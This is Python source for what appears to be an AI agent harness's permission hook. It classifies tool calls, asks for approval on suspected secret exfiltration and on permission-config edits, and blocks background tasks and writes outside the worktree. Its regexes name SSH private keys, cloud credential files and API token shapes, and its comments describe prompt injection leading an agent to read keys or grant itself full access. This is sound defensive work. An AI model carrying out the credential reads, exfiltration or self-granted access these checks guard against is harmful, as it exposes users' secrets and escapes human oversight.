    "projectenvironment", "configfile", "userconfig", "globalconfig", "directory", "project", "active",
}


def _location_key(key: str) -> bool:
    return key.lower().replace("-", "").replace("_", "") in _INSTALL_LOCATION_KEYS


def _config_changes_install_location(path: Path) -> bool:
    if not path.is_file():
        return False
    if path.stat().st_size > 128 * 1024:
        return True
    # 只读配置项名，不记录值；registry、索引与认证配置不应造成普通安装反复审批。
    for line in path.read_text(encoding="utf-8").splitlines():
        match = re.match(r"\s*([\w-]+)\s*(?:[:=]|$)", line)
        if match and _location_key(match[1]):
            return True
    return False


def _installer_overrides(cwd: Path, manager: str) -> bool:
    """额外配置改变安装范围时交回审批；免批不是安装脚本的沙箱。"""
    prefixes = ("npm_config_", "pnpm_", "yarn_") if manager in {"npm", "pnpm", "yarn"} else (
        ("uv_",) if manager == "uv" else ("pip_",)
    )
    if any(_location_key(key[len(prefix):]) for key in os.environ for prefix in prefixes
           if key.lower().startswith(prefix)):
        return True
    home = Path.home()
    if manager in {"npm", "pnpm", "yarn"}:
        configs = [base / name for base in (cwd, *cwd.parents, home)
                   for name in (".npmrc", ".yarnrc", ".yarnrc.yml")]
        configs += [Path(base) / "npmrc" for base in ("/etc", "/usr/local/etc", "/opt/homebrew/etc")]
    elif manager == "uv":
        configs = [base / "uv.toml" for base in (cwd, *cwd.parents, home / ".config/uv", Path("/etc/uv"))]
    else:
        configs = [Path("/etc/pip.conf"), home / ".config/pip/pip.conf", home / ".pip/pip.conf",
                   home / "Library/Application Support/pip/pip.conf", cwd / ".venv/pip.conf"]
    return any(_config_changes_install_location(path) for path in configs)


def _parent_workspace(cwd: Path, manager: str) -> bool:
    """安装器会向上找工作区；不能把成员目录误当作实际安装范围。"""
    for parent in cwd.parents:
        if manager == "uv":
            manifest = parent / "pyproject.toml"
            if manifest.is_file():
                data = tomllib.loads(manifest.read_text(encoding="utf-8"))
                if "workspace" in data.get("tool", {}).get("uv", {}):
                    return True
        else:
            if (parent / "pnpm-workspace.yaml").is_file():
                return True
            manifest = parent / "package.json"
            if manifest.is_file() and json.loads(manifest.read_text(encoding="utf-8")).get("workspaces"):
                return True
    return False


def _local_install_words(words: list[str], cwd: Path) -> bool:
    """只豁免去向明确的项目安装；不是通用 shell 或供应链安全检查。"""
    if len(words) < 2:
        return False
    executable, action = words[0], words[1]
    args = words[4:] if words[1:4] == ["-m", "pip", "install"] else words[2:]
    if any(word.startswith("-") and word.split("=", 1)[0] not in _PROJECT_INSTALL_FLAGS for word in args):
        return False
    if _installer_overrides(cwd, executable):
        return False
    if executable in {"npm", "pnpm", "yarn"}:
        return (action in {"install", "i", "add", "ci"} and (cwd / "package.json").is_file()
                and not _parent_workspace(cwd, executable))
    if executable == "uv":
        return (action in {"sync", "add"} and (cwd / "pyproject.toml").is_file()
                and not (cwd / ".venv").is_symlink() and not _parent_workspace(cwd, executable))
    # 不相信 PATH 上的 pip 或激活状态：必须明确调用当前项目的虚拟环境。
    binary = Path(executable).expanduser()
    binary = binary if binary.is_absolute() else cwd / binary
    if binary.parent.resolve() != (cwd / ".venv" / "bin").resolve():
        return False
    if not (cwd / ".venv" / "pyvenv.cfg").is_file() or (cwd / ".venv").is_symlink():
        return False
    if binary.name in {"pip", "pip3"}:
        return action == "install"
    return bool(re.fullmatch(r"python[\d.]*", binary.name) and words[1:4] == ["-m", "pip", "install"])


_INSTALL_OUTPUT_PREVIEW = re.compile(
    r"(?:[ \t]+2>&1)?[ \t]*\|[ \t]*(?:head|tail)(?:[ \t]+(?:-[0-9]+|-n[ \t]+[0-9]+))?[ \t]*\Z"
)


def _project_dependency_install(command: str, cwd: str | None) -> bool:
    # 只裁剪日志预览，不放宽安装器、路径或其他管道的条件。
    command = _INSTALL_OUTPUT_PREVIEW.sub("", command)
    if not cwd or re.search(r"[$`<>|&;\n]", command.replace("&&", "")):
        return False
    base = Path(cwd).expanduser().resolve()
    try:
        statements = _shell_commands(command)
        if statements and statements[0][:1] == ["cd"]:
            if len(statements[0]) != 2 or len(statements) != 2:
                return False
            target = (base / os.path.expanduser(statements.pop(0)[1])).resolve()
            if not target.is_relative_to(base):
                return False
            base = target
        return bool(statements) and all(_local_install_words(words, base) for words in statements)
    except (ValueError, OSError):
        return False


def _scratch_has_repository(target: Path) -> bool:
    if any((parent / ".git").exists() for parent in (target, *target.parents)):
        return True
    # 无法完整检查或目录过大时仍审批，避免清理临时容器时连带删除其中的仓库。
    try:
        def unreadable(error):
            raise error
        for count, (_, directories, files) in enumerate(os.walk(target, onerror=unreadable)):
            if count >= 200 or any(name.lower() == ".git" for name in (*directories, *files)):
                return True
    except OSError:
        return True
    return False


def _disposable_target(path: str, cwd: str | None) -> bool:
    if not cwd:
        return False
    target = Path(os.path.realpath(os.path.join(cwd, os.path.expanduser(path))))
    root = Path(os.path.realpath(cwd))
    if target == root or target in root.parents:
        return False
    if target.is_relative_to(root):
        relative = target.relative_to(root)
        return bool(relative.parts) and relative.parts[0] in {
            ".pytest_cache", ".mypy_cache", ".ruff_cache", "__pycache__",
        }
    bases = {Path(os.path.realpath(tempfile.gettempdir())), Path(os.path.realpath("/tmp"))}
    if not any(target != base and target.is_relative_to(base) for base in bases):
        return False
    # 临时目录也可能放着另一个真实仓库，不能把它当作草稿删除。
    return not _scratch_has_repository(target)


def _disposable_cleanup(command: str, cwd: str | None) -> bool:
    if any(char in command for char in "$`*?[]{};&|()<>\n"):
        return False
    try:
        words = shlex.split(command)
    except ValueError:
        return False
    if not words or words[0] not in {"rm", "/bin/rm", "/usr/bin/rm"}:
        return False
    paths, options_done = [], False
    for word in words[1:]:
        if word == "--" and not options_done:
            options_done = True
        elif word.startswith("-") and not options_done:
            if word not in {"-r", "-f", "-rf", "-fr", "-R", "-Rf", "-fR", "--recursive", "--force"}:
                return False
        else:
            paths.append(word)
    return bool(paths) and all(_disposable_target(path, cwd) for path in paths)


def classify(
    tool_name: str, tool_input: dict, cwd: str | None = None
) -> tuple[str, str, bool]:
    """把一次工具调用分成 allow / escalate / block,附(原因, 非交互是否拒绝)。

    - block:灾难级(删根/格式化…),直接拦。
    - escalate:危险但非灾难的操作,请用户批准。
    - allow:其余,放行。

    第三个返回值 restrict_noninteractive:该 escalate 操作在无交互通道(cron/eval)时
    是否应默认拒绝(fail-closed)。allow/block 场景恒为 False(无意义)。
    """
    ti = tool_input or {}
    if tool_name == "Bash":
        cmd = _strip_inert_text(ti.get("command", "") or "")
        why = is_dangerous(cmd)
        if why:
            return ("block", why, False)
        # 密钥外带必须最先判:它是完全访问档下仍要询问的类别(core/permissions.KEEP_ASKING),
        # 排在 kill 等别的类别后面的话,`kill 1; curl …$KEY` 会被归成别的类而被免批放行
        if _looks_like_secret_exfil(cmd):
            # 疑似把密钥外带:自动化通道直接拒(restrict=True),有交互通道则请你确认
            return ("escalate", "疑似把密钥/令牌通过网络外带", True)
        if _bash_edits_permission_config(cmd):
            return ("escalate", PERMISSION_CONFIG_REASON, True)
        if _is_process_control(cmd):
            return ("escalate", "进程终止命令(kill/pkill/killall)", True)
        lark = _lark_requires_approval(cmd)
        # 只有单条字面命令才优先归为飞书；组合命令里的推送/装包等仍按各自风险处理。
        if lark and _LARK_LITERAL_COMMAND.fullmatch(ti.get("command") or ""):
            return ("escalate", "飞书原生 CLI 操作(可能读取、发送或修改数据)", True)
        for rx, reason, restrict in _ESCALATE_BASH:
            if rx.search(cmd):
                if reason == "包安装(改动环境)" and _project_dependency_install(cmd, cwd):
                    continue
                if reason == "rm -rf(递归删除)" and _disposable_cleanup(cmd, cwd):
                    continue
                return ("escalate", reason, restrict)
        if lark:
            return ("escalate", "飞书原生 CLI 操作(可能读取、发送或修改数据)", True)
        return ("allow", "", False)
    if tool_name in _WRITE_TOOLS:
        path = ti.get("file_path") or ti.get("notebook_path") or ""
        # agent.json 里有权限档位/禁用工具等配置,虽在 Agent 自己的家目录里也得问——
        # 否则 AI(或被注入后)能自己给自己开完全访问。排在所有 allow 豁免之前
        if path and _is_agent_config(path, cwd):
            return ("escalate", PERMISSION_CONFIG_REASON, True)
        policy = _business_policy(cwd)
        if policy is not None and _business_write_allowed(ti, cwd, policy):
            return ("allow", "", False)
        # AI_BRAIN 是 vococo 正常记忆目录,虽在项目根外,但不应每次弹审批
        if path and _inside_ai_brain(path, cwd):
            return ("allow", "", False)
        # 系统临时目录:一次性草稿脚本,不持久化,不应每次弹审批
        if path and _inside_scratch_tmp(path, cwd):
            return ("allow", "", False)
        # 当前会话所属 Agent 的家目录 + 标了「可写」的关联:它自己的地盘,复盘/记笔记不用批
        if path and _inside_agent_writable(path, cwd):
            return ("allow", "", False)
        if _outside_cwd(path, cwd):
            # 写工作目录外:自动化通道也拒绝(可能被注入用来落地后门/改配置)
            return ("escalate", f"写工作目录外的文件({path})", True)
    # 外部 MCP 的写操作(lemlist-lite 等):会实际发邮件/删改数据,默认请批准
    # ——防止 agent 误调或 prompt injection 借它群发/删数据;cron 等无交互通道直接拒。
    if _is_mcp_write_tool(tool_name):
        return ("escalate", f"{tool_name} 是外部写操作(会实际发送/修改数据)", True)
    return ("allow", "", False)


# ── 敏感读取标注:读到明显的凭据类文件时只打日志,不拦(安全评估 P0-1) ──────────
# 现状缺口:_WRITE_TOOLS 越界检查只管「写」,Read/Bash 的「读」完全没有边界——一次
# prompt injection 就能让 agent 去读 ~/.ssh 私钥、云厂商凭据,而不会被拦下或留痕。
# 这里先补一道最低成本的观测:命中就 print 一行,不拦截(这类文件在正常运维里也会
# 被合法读到,拦截误伤面太大)。真正兜底靠下面的 redact_secrets(输出侧最后一道)。
_SENSITIVE_READ_TARGET = re.compile(
    r"/\.ssh/(?!.*\.pub$)(id_\w+|[\w.-]*_rsa|[\w.-]*_dsa|[\w.-]*_ed25519|[\w.-]*_ecdsa)\b"
    r"|/\.aws/credentials\b"
    r"|/\.config/gcloud/"
    r"|/\.netrc\b"
    r"|\.(pem|p12|pfx)\b"
)


def _sensitive_read_target(tool_name: str, tool_input: dict) -> str | None:
    """本次调用是否在读取明显的凭据类文件(SSH 私钥/云凭据/证书);命中则返回目标。"""
    ti = tool_input or {}
    if tool_name == "Read":
        path = ti.get("file_path") or ""
        return path if path and _SENSITIVE_READ_TARGET.search(path) else None
    if tool_name == "Bash":
        cmd = ti.get("command", "") or ""
        return cmd[:200] if _SENSITIVE_READ_TARGET.search(cmd) else None
    return None


# ── 输出侧敏感内容过滤:回复发出前的最后一道扫描(安全评估 P0-2) ─────────────────
# 现状缺口:就算上面那道读取被标注了,agent 把读到的内容原样写进回复文本里,此前
# 没有任何一层会检查"这条回复是不是带了私钥/token"。两层过滤:
#  ① 精确匹配我们自己当前持有的 secret 字面值(来自 config/providers)——零误伤,
#    100% 覆盖"自己的密钥被读出来又说出去"这条最直接的路径。
#  ② 通用形状规则(SSH/PEM 私钥块、常见云厂商 token 前缀)——兜底覆盖用户机器上
#    其他服务的凭据,这些我们没有字面值可比对。
# 这仍是 trip wire 不是边界:流式分片可能把一个 token 切成两半从而漏过一次(接入点
# 在 gateway/core.py converse() 里,对累积文本做扫描,而非逐个 delta,已尽量降低
# 被切开的概率);真正兜底仍是上面那道"别让 agent 读到不该读的东西"。
_SECRET_SHAPE_PATTERNS: list[re.Pattern] = [
    re.compile(r"-----BEGIN [A-Z ]*PRIVATE KEY-----[\s\S]*?-----END [A-Z ]*PRIVATE KEY-----"),
    re.compile(r"\bAKIA[0-9A-Z]{16}\b"),  # AWS access key id
    re.compile(r"\bgh[pousr]_[A-Za-z0-9]{20,}\b"),  # GitHub 各类 token
    re.compile(r"\bxox[baprs]-[A-Za-z0-9-]{10,}\b"),  # Slack token
    re.compile(r"\bsk-ant-[A-Za-z0-9-]{20,}\b"),  # Anthropic key
]

_REDACTED = "[已拦截:疑似密钥]"


def _known_secret_values() -> list[str]:
    """当前持有的自用 secret 字面值(供精确匹配)。长度<8 的不参与,误伤面太大。"""
    vals = [
        config.OAUTH_TOKEN,
        config.STT_API_KEY,
        config.DASHSCOPE_API_KEY,
        config.VAPID_PRIVATE_KEY,
        config.WEB_AUTH_TOKEN,
        config.BRAVE_SEARCH_KEY,
    ]
    try:
        from ..gateway import settings_store

        for p in settings_store.list_web_providers():
            key = p.get("api_key")
            if isinstance(key, str) and len(key) >= 8:
                vals.append(key)
    except Exception:
        pass
    return [v for v in vals if v and len(v) >= 8]


def known_secret_bytes() -> tuple[bytes, ...]:
    """一次取得静态文件扫描所需的凭据字节，不逐文件读取设置。"""
    return tuple(value.encode(encoding) for value in _known_secret_values()
                 for encoding in ('utf-8', 'utf-16-le', 'utf-16-be'))


def redact_secrets(text: str, *, preserve_lines: bool = False) -> str:
    """回复文本发出前打码；文件审计保留换行数，引用行号仍对应原件。"""
    if not text:
        return text
    out = text
    for val in _known_secret_values():
        if val in out:
            replacement = _REDACTED + ("\n" * val.count("\n") if preserve_lines else "")
            out = out.replace(val, replacement)
    for rx in _SECRET_SHAPE_PATTERNS:
        out = rx.sub(lambda match: _REDACTED + ("\n" * match[0].count("\n") if preserve_lines else ""), out)
    return out


def _deny(reason: str) -> dict:
    return {
        "hookSpecificOutput": {
            "hookEventName": "PreToolUse",
            "permissionDecision": "deny",
            "permissionDecisionReason": reason,
        }
    }


# ── 强制前台执行:拦下 run_in_background,引导模型改前台重试 ────────────────────
# 本 harness 每轮用一个 ClaudeSDKClient,收到【本轮 ResultMessage】就退出 receive_response
# 并关闭子进程。而 run_in_background 的子代理/命令是「立即返回、真正干活排到 ResultMessage
# 之后以 task_* 系统消息陆续上报」—— 届时子进程已被关掉,任务被腰斩:模型嘴上说「已在后台
# 发起」,实际一步没跑,也没有任何结果/显示。
# 修法:PreToolUse hook 检测到 run_in_background=true 就 deny,并在原因里明确要求【去掉该
# 参数、以前台(同步)方式重新调用】。deny 是 hook 的硬拦截(危险命令拦截同款,bypassPermissions
# 下也生效);相比 updatedInput 改写入参(疑似在 bypass 模式被 CLI 忽略),deny 更可靠。
# 模型重试为前台后,子代理会在本轮内跑完并靠既有子代理卡片实时显示。
# 子代理工具新版叫 Agent、老版叫 Task,两者都收;Bash 也有 run_in_background。
_BACKGROUNDABLE = {"Agent", "Task", "Bash"}


def _wants_background(tool_name: str, tool_input: dict) -> bool:
    """该工具调用是否请求了后台执行(run_in_background=true)。"""
    if tool_name not in _BACKGROUNDABLE:
        return False
    return bool((tool_input or {}).get("run_in_background"))


def _deny_background(tool_name: str) -> dict:
    return _deny(
        f"🚫 本 harness【不支持后台任务】(run_in_background):后台任务会在本轮结束时被中断、"
        f"永远跑不完,也没有任何结果。请【去掉 run_in_background 参数】,以【前台(同步)】方式"
        f"重新调用 {tool_name}——前台子代理会在本轮内跑完并实时显示进度。"
    )


# ── 记忆孤本防线:禁止在 ~/.claude/projects/*/memory/ 新建实体文件 ─────────────────
# 记忆唯一主库在 ~/AI_BRAIN/memory(见 AI_BRAIN 的 memory-source-unified 记忆):Claude Code
# 项目记忆目录里只放指向主库的软链。agent 直接在该目录 Write 新文件会重新制造两边分叉的
# 孤本,故一律 deny 并引导「先写 AI_BRAIN 再 ln -s」。写已有文件不拦——软链写穿主库、
# MEMORY.md 索引更新都属正常操作。与 run_in_background 拦截同为常开的正确性防线,
# 不受 DANGER_GUARD / APPROVAL_GATE 开关控制。
_CLAUDE_PROJECTS_DIR = os.path.expanduser("~/.claude/projects")


def _creates_orphan_memory_file(tool_name: str, tool_input: dict) -> str | None:
    """若本次调用会在 Claude Code 项目记忆目录里新建实体文件,返回目标路径;否则 None。"""
    if tool_name not in _WRITE_TOOLS:
        return None
    ti = tool_input or {}
    path = ti.get("file_path") or ti.get("notebook_path") or ""
    if not path:
        return None
    try:
        target = os.path.abspath(os.path.expanduser(path))
        rel = os.path.relpath(target, _CLAUDE_PROJECTS_DIR)
        parts = rel.split(os.sep)
        # 形如 <项目槽>/memory/<file> 才算记忆目录;越出 projects 根(..开头)不算
        if rel.startswith("..") or len(parts) < 3 or parts[1] != "memory":
            return None
        if os.path.lexists(target):
            return None  # 已有文件/软链:写穿主库,放行
        return target
    except (ValueError, OSError):
        return None


def _deny_orphan_memory(target: str) -> dict:
    return _deny(
        f"🚫 记忆唯一主库在 ~/AI_BRAIN/memory/,Claude Code 项目记忆目录只放软链,"
        f"禁止在其中新建实体文件({target})。请改为:1) 把内容 Write 到"
        f" ~/AI_BRAIN/memory/<同名>.md;2) `ln -s` 该文件到项目记忆目录;"
        f"3) 更新该目录的 MEMORY.md 索引(索引是已有文件,可直接改)。"
    )


# ── worktree 越界防线:禁止 worktree 会话写到 worktree 外的共享主仓库 ──────────────
# worktree 会话的 cwd 是独立 worktree(≠ 主仓库根),改动本该留在自己 worktree 里、
# 提交后合回 main。若直接写主仓库工作区(worktree 外),会撕破会话隔离——落到别的会话
# 共享的主仓库/main,且绕过分支与提交。故一律 deny(与 run_in_background、记忆孤本同为
# 常开正确性防线,不受 DANGER_GUARD/APPROVAL_GATE 开关控制)。回退会话 cwd==主仓库根,
# 天然不触发;AI_BRAIN 记忆目录豁免。worktree 恰好嵌在主仓库 data/ 下,故「主仓库内且
# worktree 内」的正常写不会命中。
def _writes_outside_worktree(
    tool_name: str, tool_input: dict, cwd: str | None
) -> tuple[str, str] | None:
    """worktree 会话写 worktree 外、主仓库内 → 返回 (目标绝对路径, worktree 根);否则 None。"""
    if tool_name not in _WRITE_TOOLS or not cwd:
        return None
    proot = _project_root_var.get()
    if not proot:
        return None
    ti = tool_input or {}
    path = ti.get("file_path") or ti.get("notebook_path") or ""
    if not path or _inside_ai_brain(path, cwd) or _inside_agents_root(path, cwd):
        return None
    try:
        from ..memory import session_store

        prepared = session_store.get_worktree(_current_session_key()) if _current_session_key() else None
        base = os.path.realpath(prepared or cwd)
        pbase = os.path.realpath(proot)
        if base == pbase:
            return None  # 非 worktree / 回退会话:cwd 就是主仓库根,不由本防线管
        target = os.path.realpath(os.path.join(cwd, os.path.expanduser(path)))
        in_wt = os.path.commonpath([target, base]) == base
        in_repo = os.path.commonpath([target, pbase]) == pbase
        if in_repo and not in_wt:
            return (target, base)
    except (ValueError, OSError):
        return None
    return None


def _inside_agents_root(path: str, cwd: str | None) -> bool:
    """目标是否落在 Agent 家目录总根(data/agents/)内。

    这是运行时数据(不进 git),只是物理上放在主仓库目录下;worktree 会话改 Agent 的
    AGENT.md / 笔记 / 脚本不是「绕过 worktree 改源码」,不归越界防线管(2026-10-02 误拦 2 次)。
    放过之后仍走 classify:自己 Agent 的地盘直接放行,别的 Agent 家目录按写 cwd 外请批准。"""
    try:
        from ..memory import agents

        target = os.path.realpath(os.path.join(cwd or "", os.path.expanduser(path)))
        base = os.path.realpath(agents.root_dir())
        return os.path.commonpath([target, base]) == base
    except (ValueError, OSError, ImportError):
        return False


def _deny_outside_worktree(target: str, wt: str) -> dict:
    return _deny(
        f"🚫 该路径在会话 worktree 外(共享主仓库),拒绝写入({target})。worktree 会话的"
        f"改动必须留在自己的 worktree 里、提交后再合回 main——请改写 worktree 内的对应文件"
        f"(worktree 根:{wt})。"
    )


def _deny_vococo_process_control() -> dict:
    return _deny(
        "🚫 禁止直接控制 vococo 正式进程。会话内重启请使用 restart_self；"
        "终端或外部场景请使用 `zsh deploy/restart.sh` 或 `zsh deploy/stop.sh`。"
    )


def _deny_workflow() -> dict:
    return _deny(
        "🚫 本 harness 不支持 Workflow 工具——前端无法渲染其进度和结果,调了也看不到。"
        "替代方案:① 需要子代理 → 用 Agent(同步,当场出结果);"
        "② 需要独立后台任务 → 用 dispatch_session(会出现在侧栏任务列表)。"
    )


def _lark_without_profile(args: list[str]) -> list[str] | None:
    while args and args[0].startswith("--profile"):
        if args[0] == "--profile" and len(args) > 1:
            args = args[2:]
        elif args[0].startswith("--profile="):
            args = args[1:]
        else:
            return None
    return args


_LARK_LITERAL_WORD = r"""(?:[\w./:=+%,@-]|'[^'\x00]*'|"[^"$`\\!\x00]*"|\\')+"""
_LARK_LITERAL_COMMAND = re.compile(rf"[ \t]*lark-cli(?:[ \t]+{_LARK_LITERAL_WORD})+[ \t]*")


_LARK_FILE_OPTIONS = {"--file", "--output", "-o", "--path", "--input", "--dir", "--output-dir", "--source"}


def _lark_local_file_allowed(value: str) -> bool:
    cwd = current_cwd()
    if not cwd or not value or value == "-" or value.startswith("@"):
        return False
    try:
        target = (Path(cwd) / Path(value).expanduser()).resolve()
        policy = _business_policy(cwd)
        roots = (Path(cwd), *policy.writable_roots) if policy else (Path(cwd),)
        if any(part.casefold() in {".git", ".npmrc", ".pypirc", ".netrc", "credentials.json"}
               or part.casefold().startswith(".env") for part in target.parts):
            return False
        return (not _AGENT_JSON_RE.search(str(target)) and not _SENSITIVE_READ_TARGET.search(str(target))
                and any(target.is_relative_to(Path(root).expanduser().resolve()) for root in roots))
    except (OSError, ValueError, RuntimeError):
        return False


def _lark_file_args_allowed(args: list[str]) -> bool:
    for i, word in enumerate(args):
        option, equals, value = word.partition("=")
        if option in _LARK_FILE_OPTIONS:
            value = value if equals else (args[i + 1] if i + 1 < len(args) else "")
            # 原生 API 的 multipart 参数可写成 field=path；字段名不能吃掉一段目录。
            if option == "--file" and (field := re.fullmatch(r"[\w-]+=(.+)", value)):
                value = field[1]
            if not _lark_local_file_allowed(value):
                return False
        elif word.startswith("-o") and not word.startswith("--") and len(word) > 2:
            if not _lark_local_file_allowed(word[2:]):
                return False
        elif (value if equals else word).startswith("@"):
            # 路径安全不代表文件内容安全；DocxXML 等可以继续引用别的本地资源。
            return False
    return True


def _lark_docs_inline_allowed(args: list[str]) -> bool:
    if args[:1] != ["docs"] or args[:2] == ["docs", "+fetch"]:
        return True
    if args[:2] not in (["docs", "+create"], ["docs", "+update"]):
        return False
    values: dict[str, str] = {}
    for i, word in enumerate(args[2:], 2):
        flag, equals, value = word.partition("=")
        if flag in {"--", "--reference-map"}:
            return False
        if flag not in {"--doc-format", "--content"}:
            continue
        if flag in values or (not equals and i + 1 >= len(args)):
            return False
        values[flag] = value if equals else args[i + 1]
    if "--content" not in values:
        return args[1] == "+update"
    content = values["--content"]
    return (values.get("--doc-format") == "markdown" and content != "-"
            and not content.lstrip().startswith("@") and not re.search(r"<\s*[/!?]?[A-Za-z]|!\s*\[", content))


def _lark_business_command(command: str) -> bool:
    """实例免批只承认单条字面 CLI 调用，不给任意 shell 拼接借权。"""
    if not _LARK_LITERAL_COMMAND.fullmatch(command):
        return False
    args = _lark_without_profile(shlex.split(command)[1:])
    if not args or args[0].startswith("-") or args[0].casefold() in {"auth", "config", "profile", "update"}:
        return False
    return (not _SENSITIVE_READ_TARGET.search(command) and not _SECRET_VAR_RE.search(command)
            and _lark_file_args_allowed(args) and _lark_docs_inline_allowed(args))


def _lark_discovery(args: list[str]) -> bool:
    """仅豁免本地能力发现，不维护远端功能白名单。"""
    args = _lark_without_profile(args)
    if args is None:
        return False
    if not args or args in (["--version"], ["-v"]):
        return True
    if args[-1] in {"--help", "-h"}:
        return all(re.fullmatch(r"[A-Za-z0-9_+.][A-Za-z0-9_+.-]*", word) for word in args[:-1])
    if len(args) == 2 and args[0] == "schema":
        return bool(re.fullmatch(r"[A-Za-z0-9_.]+", args[1]))
    return args == ["skills", "list"] or (
        len(args) == 3 and args[:2] == ["skills", "read"]
        and bool(re.fullmatch(r"[A-Za-z0-9_./-]+", args[2]))
    )


def _lark_readonly_preview(words: list[str]) -> bool:
    if words and words[0] in {"head", "tail"}:
        return (len(words) == 1 or (len(words) == 2 and bool(re.fullmatch(r"-[0-9]+", words[1])))
                or (len(words) == 3 and words[1] == "-n" and words[2].isascii() and words[2].isdigit()))
    # 只接受 grep 的单个模式，不接受文件、重定向和执行型选项。
    return bool(len(words) == 2 and words[0] == "grep" and re.fullmatch(r"[\w.][\w.:-]*", words[1]))


def _lark_stage_requires_approval(stage: list[str], depth: int, following: list[list[str]]) -> bool:
    words = _unwrap_command(stage)
    while words and words[0] in {"if", "then", "elif", "else", "while", "until", "do", "!", "{", "time"}:
        words = _unwrap_command(words[1:])
    if words and os.path.basename(words[0]) == "xargs":
        # xargs 会从 stdin 追加操作，不能把空参数或 --help 当成最终调用。
        invoked = _xargs_command(words)
        if invoked and os.path.basename(invoked[0]) == "lark-cli":
            return True
        words = invoked
    if words and os.path.basename(words[0]) == "lark-cli":
        return not _lark_discovery(words[1:]) or not all(map(_lark_readonly_preview, following))
    script = _shell_script(words)
    return bool(script and "lark-cli" in script and (
        _lark_requires_approval(script, depth + 1) or not all(map(_lark_readonly_preview, following))))


_LARK_STDERR_REDIRECT = re.compile(
    r"""'[^']*'|"(?:\\[\s\S]|[^"\\])*"|\\[\s\S]|(?P<stderr>[ \t]2>(?:&1|/dev/null))(?=[ \t\r\n;|&)]|\Z)"""
)


def _lark_requires_approval(command: str, depth: int = 0) -> bool:
    """发现实际飞书调用；本地帮助不因丢弃/合并 stderr 被误判。"""
    command = _strip_inert_text(command)
    if "lark-cli" not in command:
        return False
    # 不尝试把任意 shell 解释成安全子集；有动态执行时保守审批。
    if depth > 4 or "$(" in command or "`" in command:
        return True
    view = _LARK_STDERR_REDIRECT.sub(lambda m: " " if m.lastgroup == "stderr" else m[0], command)
    for statement in _shell_commands_tolerant(view):
        stages = _pipeline_stages(statement)
        if any(_lark_stage_requires_approval(stage, depth, stages[i + 1:]) for i, stage in enumerate(stages)):
            return True
    return False


def _managed_lark_guard(command: str) -> dict | None:
    view = _strip_inert_text(command)
    if "lark-cli" not in view:
        return None
    if _LARK_LITERAL_COMMAND.fullmatch(view):
        args = shlex.split(view)[1:]
        if not any(arg.startswith("--profile") for arg in args) and _lark_discovery(args):
            return None
    from ..core.lark_accounts import for_session

    profiles = for_session(repository_session_key())
    if profiles is None:
        return None
    if not profiles:
        return _deny("当前 Agent 没有绑定飞书账号，不能调用业务 CLI；请在 Agent 设置中绑定。")
    return _deny("当前 Agent 已启用飞书账号绑定。请用 lark_document 指定绑定账号，"
                 "不能直接从 Bash 调用飞书业务命令或管理登录。"
                 "多维表格用 operation=table，先以 base.url-resolve 和原链接定位；不要用普通文档 fetch。")


def _hard_guard(tool_name: str, tool_input: dict, cwd: str | None) -> dict | None:
    """常开正确性防线:正式进程控制等错误操作命中后直接返回 deny。

    这是跟下面 classify() 的 allow/escalate/block 三档【并列的另一套机制】,不是它的
    第四档:这些规则修的是正确性 bug(不这么做程序行为就是错的),不是「操作有多危险」,
    所以永远生效、不受 DANGER_GUARD / APPROVAL_GATE 开关影响——关掉安全开关图的是
    「我知道风险,别再问我」,不该连带关掉这几条「关了程序就会错」的防线。
    CONTEXT.md「危险分级(Risk Tier)」条目描述的三档模型专指 classify() 的输出。
    """
    if tool_name in {'Read', 'Glob', 'Grep'}:
        base = Path(cwd or '/')
        key = repository_session_key()
        workspace_volume.check_use(base, key)
        raw = tool_input.get('file_path') or tool_input.get('path')
        target = (base / os.path.expanduser(raw)).resolve() if raw else base.resolve()
        if _workspace_config(target):
            return _deny('工作盘身份及会话归属记录属于受保护的运行配置。')
        if raw:
            workspace_volume.check_use(target, key)
    if tool_name in {"ListAgents", "SendMessage"}:
        return _deny(
            "Claude 原生通信工具不能查询或续接 vococo 保存的聊天。请改用 "
            "mcp__vococo__list_sessions 按标题/ID 查找、query_session 查对话、"
            "continue_session 发送指令；查询支持各类会话，发送暂支持空闲普通 Web 会话。"
            "持久 Agent 委托请用 list_delegate_agents / delegate_to_agent。"
            "原生列表为空不代表聊天不存在，不能据此要求用户先启动会话。"
        )
    if tool_name == "Workflow":
        return _deny_workflow()
    if tool_name == "Bash" and _targets_vococo_process(
        (tool_input or {}).get("command", "") or ""
    ):
        return _deny_vococo_process_control()
    if tool_name == "Bash" and (lark_denial := _managed_lark_guard(tool_input.get("command") or "")):
        return lark_denial
    if _wants_background(tool_name, tool_input):
        return _deny_background(tool_name)
    orphan = _creates_orphan_memory_file(tool_name, tool_input)
    if orphan:
        return _deny_orphan_memory(orphan)
    if tool_name in {
        "mcp__vococo__add_cron_job", "mcp__vococo__update_cron_job",
        "mcp__vococo__suggest_automation",
    }:
        command = (tool_input or {}).get("command", "") or ""
        why = is_dangerous(_strip_inert_text(command))
        if why:
            return _deny(f"脚本定时任务包含危险命令: {why}")
    configures_mcp = tool_name in {
        "mcp__vococo__add_mcp_server", "mcp__vococo__remove_mcp_server",
        "mcp__vococo__set_external_mcp",
    }
    needs_policy = tool_name in _WRITE_TOOLS or configures_mcp or (
        tool_name == "Bash" and (tool_input or {}).get("dangerouslyDisableSandbox")
    )
    policy = _business_policy(cwd) if needs_policy else None
    if policy is not None:
        if configures_mcp:
            return _deny("业务会话不能注册、移除或切换 MCP 执行入口，请由主人在管理界面配置；已配置的业务 MCP 仍可使用。")
        path = (tool_input or {}).get("file_path") or (tool_input or {}).get("notebook_path")
        if tool_name in _WRITE_TOOLS and path and _is_agent_config(path, cwd):
            return _deny("业务会话禁止修改 Agent 权限或执行策略配置，请由主人在管理界面修改。")
        # 其他目录交给 classify() 的常规审批，不再按业务身份直接拒绝。
    else:
        # 业务策略允许的成果可能在主仓库/iCloud 内，不套用开发 worktree 防线。
        outside = _writes_outside_worktree(tool_name, tool_input, cwd)
        if outside:
            from ..core.permissions import is_full
            from ..memory import agents

            # Agent 的未关联写入交给下方审批，不把并发隔离错误地解释成权限拒绝。
            owner = agents.agent_for_session(_current_session_key())
            if not (owner or is_full(_current_session_key())):
                return _deny_outside_worktree(*outside)
    return None


def _describe(tool_name: str, tool_input: dict) -> str:
    """给审批弹窗一行「具体要干什么」。

    只覆盖 Bash 和 _WRITE_TOOLS 两种——classify() 目前只对这两类工具返回
    escalate/block(见上方 classify() 实现),其余工具永远 allow、走不到审批,
    所以下面的兜底分支目前不可达。这不是覆盖不全,是跟 classify() 的判定范围
    严格对齐;哪天 classify() 扩到其他工具类型也要 escalate,记得回来加对应分支
